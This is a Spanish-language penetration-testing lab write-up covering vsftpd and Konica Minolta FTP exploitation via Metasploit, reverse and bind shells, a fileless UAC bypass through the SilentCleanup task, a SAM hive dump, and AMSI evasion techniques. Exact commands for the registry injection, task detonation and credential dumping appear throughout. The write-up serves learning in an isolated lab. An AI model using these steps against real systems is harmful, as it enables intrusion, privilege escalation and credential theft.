# Caso 04 — Windows: Explotación, Bypass de UAC y Evasión de AMSI
`Windows Exploitation` · `Privilege Escalation` · `Defense Evasion` · `AV Bypass`

## TL;DR

Laboratorio de pentesting en red NAT aislada con tres objetivos: Metasploitable2, Windows 10 y Kali como atacante. Sobre Metasploitable se explota la backdoor de vsftpd 2.3.4 para obtener una shell root. Sobre Windows 10 se explota un buffer overflow en Konica Minolta FTP Utility para obtener una sesión Meterpreter, comparando reverse shell y bind shell como vectores de acceso. En la segunda parte, ya con acceso al sistema, se salta el UAC de Windows 10 mediante inyección de variables de entorno en la tarea programada `SilentCleanup` (técnica fileless que no requiere escribir nada al disco), y se evade el AMSI mediante tres técnicas de complejidad progresiva: ofuscación por Base64, parcheo de memoria de `amsi.dll` vía reflexión .NET, y generación dinámica de payloads ofuscados.

**Entorno:**
```
[Kali Linux] ──> [Metasploitable2 (10.0.3.6)]
             ──> [Windows 10     (10.0.3.4) ]
             (Red NAT aislada, Firewall y Defender deshabilitados para el lab)
```

---

## Parte 1 — Metasploitable2: vsftpd 2.3.4 Backdoor

### Reconocimiento

Escaneo completo de puertos seguido de detección de versiones y scripts de enumeración:

```bash
nmap --open -p- --min-rate 5000 -vvv -n 10.0.3.6 -oN allports
nmap -sCV -p 22,21,80... 10.0.3.6
```

![Nmap puertos completo](img/01-metasploitable-nmap-completo.png)
![Nmap versiones y servicios](img/02-metasploitable-nmap-versiones.png)

Entre los múltiples servicios expuestos, el más crítico es el puerto 21: corre **vsftpd 2.3.4**, una versión con una backdoor introducida en el repositorio oficial en 2011. La vulnerabilidad funciona enviando una cadena con `:)` en el campo de usuario, lo que hace que el sistema abra una shell en el puerto 6200.

### Explotación

Confirmo la disponibilidad de exploit público con `searchsploit`:

```bash
searchsploit vsftpd 2.3.4
```

![searchsploit vsftpd](img/03-vsftpd-searchsploit.png)

Selecciono el módulo de Metasploit y configuro los parámetros:

```bash
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.0.3.6
set LHOST 10.0.3.7
run
```

![Configuración Metasploit](img/04-vsftpd-metasploit-config.png)
![Opciones del módulo](img/05-vsftpd-metasploit-opciones.png)

El exploit dispara la backdoor, obtenemos sesión Meterpreter y confirmamos acceso root directo. Estabilizamos la shell para facilitar la navegación:

```bash
meterpreter > getuid   # Server username: root
meterpreter > shell
python -c 'import pty; pty.spawn("/bin/bash")'
```

![Shell root en Metasploitable](img/06-vsftpd-shell-root.png)

---

## Parte 2 — Windows 10: Konica Minolta FTP Utility (Buffer Overflow)

### Reconocimiento

Con el servicio FTP Utility activo en la máquina Windows, lanzo recon desde Kali:

```bash
nmap -sCV -p- 10.0.3.4 --targeted
```

El escaneo profundo identifica en el puerto 21 el servicio **Konica Minolta FTP Utility ftpd 1.00** — una versión vulnerable a un ataque de desbordamiento de búfer en el comando `CWD`.

![Nmap Windows - versiones y servicios](img/07-windows-nmap-profundo.png)

### Explotación

Busco el módulo en Metasploit y lo selecciono:

```bash
msf > search Konica
use exploit/windows/ftp/kmftp_utility_cwd
```

![Búsqueda del módulo](img/08-konica-metasploit-search.png)
![Info del módulo](img/09-konica-metasploit-info.png)

Configuro RHOSTS, LHOST y el payload `windows/meterpreter/reverse_tcp`. El exploit corrompe la memoria del servicio FTP forzando a la máquina Windows a establecer una conexión de vuelta a Kali, abriendo una sesión Meterpreter con el usuario `WINTP-A\adrian_sec`.

![Sesión Meterpreter](img/10-konica-reverse-shell.png)

### Reverse Shell vs Bind Shell

Con acceso establecido, demuestro ambos tipos de payload sobre el mismo exploit para ilustrar la diferencia en el comportamiento de la conexión:

| Característica | Reverse Shell | Bind Shell |
|---|---|---|
| Inicia la conexión | La víctima se conecta al atacante | El atacante se conecta a la víctima |
| Configuración | Requiere definir LHOST | Requiere definir RHOSTS |
| Evasión de firewall | Alta — es tráfico saliente | Baja — es tráfico entrante, suele bloquearse |
| Contexto ideal | Víctima tras firewall/NAT | Objetivo con IP pública accesible |

**Evidencia Reverse Shell** — solo requiere configurar LHOST, la víctima inicia la conexión al puerto 4444:

![Reverse shell evidencia](img/11-reverse-shell-evidencia.png)

**Evidencia Bind Shell** — reconfiguro con payload `windows/meterpreter/bind_tcp`, el exploit abre el puerto 4444 en la víctima y Metasploit se conecta contra esa IP:

![Bind shell opciones](img/12-bind-shell-opciones.png)
![Bind shell sesión activa](img/13-bind-shell-sesion.png)

> 🔴 **Por qué importa entender la diferencia:** elegir el payload equivocado en un engagement real puede hacer que el exploit "falle" sin que haya ningún problema técnico — si el firewall de la víctima bloquea entrante pero no saliente, un bind shell nunca establecerá sesión aunque el overflow sea exitoso.

---

## Parte 3 — Bypass de UAC (fileless, via SilentCleanup)

### Contexto: qué es UAC y por qué bypassearlo

El User Account Control (UAC) establece una barrera entre el nivel de integridad Medium (usuario estándar) y High (administrador). Sin saltarlo, aunque tengamos una sesión en el sistema, no podemos: volcar el SAM, desactivar el antivirus, modificar `HKLM` en el registro, ni realizar ninguna acción que requiera token elevado. El bypass silencioso es especialmente valioso porque el usuario no recibe ningún prompt de confirmación.

### Investigación del vector

Investigo en MITRE ATT&CK (T1548.002), el blog de Chema Alonso y el repositorio de Enigma0x3, e identifico la tarea programada `\Microsoft\Windows\DiskCleanup\SilentCleanup` como vector clásico. La tarea invoca `%windir%\system32\cleanmgr.exe` — al ser `%windir%` una variable de entorno que se puede redefinir en el registro del usuario actual sin privilegios, podemos redirigir la ejecución a cualquier binario arbitrario. La técnica es **fileless**: no escribe nada al disco.

Punto de partida — usuario con integridad Medium (estándar):

![Usuario con nivel Medium](img/14-uac-windows-user-medium.png)
![whoami /groups confirma Medium Mandatory Level](img/15-uac-whoami-groups.png)

### Ejecución

**Paso 1 — Inyección en el registro:**

```powershell
New-ItemProperty -Path "HKCU:\Environment" -Name "windir" -Value "cmd.exe /c start cmd.exe &&" -Force
```

Redefinimos `%windir%` para que en lugar del directorio raíz de Windows, lance una `cmd.exe` nueva que heredará el nivel de privilegio elevado de la tarea programada.

![Inyección en registro HKCU](img/16-uac-registro-inyeccion.png)

**Paso 2 — Detonación:**

```powershell
schtasks /run /tn "Microsoft\Windows\DiskCleanup\SilentCleanup" /I
```

La tarea se ejecuta con el privilegio heredado del proceso de limpieza de disco — que es High — y al leer la variable `%windir%` del registro, lanza nuestra `cmd.exe` maliciosa con esa integridad.

![Detonación de la tarea](img/17-uac-silentcleanup-detonacion.png)

**Paso 3 — Verificación del impacto:**

Intento extraer el fichero SAM (base de datos de hashes de contraseñas) desde una consola sin privilegios:

```cmd
reg save HKLM\SAM sam_test.save   # → ERROR: A required privilege is not held
```

![Acceso denegado desde consola normal](img/18-uac-acceso-denegado-sam.png)

Repito desde la consola elevada obtenida por el bypass:

```cmd
reg save HKLM\SAM %USERPROFILE%\Desktop\sam_elevado.save   # → The operation completed successfully.
```

![SAM volcado exitoso](img/19-uac-sam-volcado-exitoso.png)

El resultado en disco lo deja claro: `sam_test.save` = 0 KB (acceso denegado), `sam_elevado.save` = 36 KB (volcado real).

![Ficheros en disco: 0KB vs 36KB](img/20-uac-ficheros-sam-disco.png)

---

## Parte 4 — Evasión de AMSI (tres técnicas progresivas)

### Contexto: qué es AMSI y por qué es difícil de evadir

El Antimalware Scan Interface (AMSI) actúa como puente entre las aplicaciones (PowerShell, WScript, .NET) y el antivirus, escaneando los comandos **en memoria antes de ejecutarlos**. A diferencia de un antivirus basado en ficheros, no basta con cambiar el nombre del script o comprimirlo — el contenido se inspecciona en tiempo de ejecución. Su punto débil: no es un proceso aislado sino una DLL (`amsi.dll`) cargada en la sesión del usuario, lo que la hace manipulable desde dentro.

### Técnica 1 — Ofuscación por concatenación y Base64

Compruebo primero que AMSI está activo:

```powershell
amsiutils   # → bloqueado: "script contiene elementos malintencionados"
```

La evasión clásica: fragmentar la cadena prohibida y codificarla en Base64, de forma que AMSI nunca vea la firma completa en memoria de una vez.

```powershell
$malicius = "am" + "siutils"
[convert]::ToBase64String([Text.encoding]::UTF8.GetBytes($malicius))
# → YW1zaXV0aWxz
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("YW1zaXV0aWxz"))
# → amsiutils  (ejecutado sin bloqueo)
```

![AMSI evasión por Base64](img/21-amsi-deteccion-inicial.png)

### Técnica 2 — Parcheo de memoria (amsiInitFailed)

Cuando las firmas se actualizan y ya no basta la ofuscación de strings, la siguiente capa es atacar la DLL directamente. Usando reflexión .NET, localizo en memoria la dirección del flag `amsiInitFailed` dentro de `amsi.dll` y lo sobrescribo a `true`, haciendo creer al sistema que el motor de escaneo falló al iniciarse — lo que desactiva AMSI para toda la sesión.

Basado en el script de Tihanyin (AMSI_bypass_2021_09.ps1):

```powershell
$A="<payload ofuscado que localiza y parchea amsiInitFailed>"
# Tras ejecutarlo: amsiutils → CommandNotFoundException (ya no hay bloqueo de AMSI)
```

![Parcheo de memoria amsiInitFailed](img/22-amsi-memory-patch.png)

### Técnica 3 — Generación dinámica de payloads ofuscados

Para entornos con defensas más modernas que detectan los patches conocidos, uso [amsi.fail](https://amsi.fail) — un generador online de fragmentos PowerShell altamente ofuscados que interrumpen la comunicación entre la aplicación y el motor AMSI de formas distintas en cada generación, haciendo inviable la detección por firma estática.

![Payloads dinámicos de amsi.fail](img/23-amsi-dynamic-payloads.png)

> 🔴 **La progresión importa:** estas tres técnicas no son equivalentes. La Técnica 1 falla en cuanto Microsoft actualiza las firmas de detección de Base64 conocido. La Técnica 2 funciona más tiempo pero el propio script de parcheo puede ser firmado. La Técnica 3 genera payloads únicos por generación, haciendo el juego del gato y el ratón mucho más complejo para el defensor. Entender en qué capa opera cada técnica — firma estática, comportamiento en memoria, patrón del patch — es lo que permite adaptarse cuando una deja de funcionar.

---

## Reflexión general

Este caso cubre un eje que los anteriores no tocaban: **evasión de defensas nativas de Windows**. La diferencia entre "tengo acceso" y "tengo control útil" en un sistema Windows moderno es exactamente esta: UAC limita lo que puedes hacer aunque tengas sesión, y AMSI bloquea las herramientas que necesitas para escalar. Ninguno de los dos es infalible — ambos tienen superficie de ataque derivada de su propio diseño (dependencia de variables de entorno en UAC, DLL en sesión de usuario en AMSI) — pero entender su arquitectura es el prerequisito para saltarlos de forma consistente.

---

## Resumen

| Fase | Técnica | Resultado |
|---|---|---|
| Recon Metasploitable | nmap -sCV | vsftpd 2.3.4 identificado |
| Explotación Metasploitable | vsftpd backdoor (Metasploit) | Shell root |
| Recon Windows | nmap targeted | Konica Minolta ftpd 1.00 vulnerable |
| Explotación Windows | kmftp_utility_cwd (buffer overflow) | Meterpreter |
| Comparativa payloads | Reverse shell vs Bind shell | Demostración de ambos vectores |
| Bypass UAC | SilentCleanup + inyección en registro | cmd.exe con integridad High, volcado de SAM |
| Evasión AMSI 1 | Concatenación + Base64 | Evasión por firma estática |
| Evasión AMSI 2 | Parcheo amsiInitFailed vía reflexión .NET | AMSI desactivado en sesión |
| Evasión AMSI 3 | Payloads dinámicos (amsi.fail) | Evasión resistente a actualizaciones de firma |

## Herramientas utilizadas
`nmap` `searchsploit` `Metasploit Framework` `msfconsole` `PowerShell` `MITRE ATT&CK` `amsi.fail`
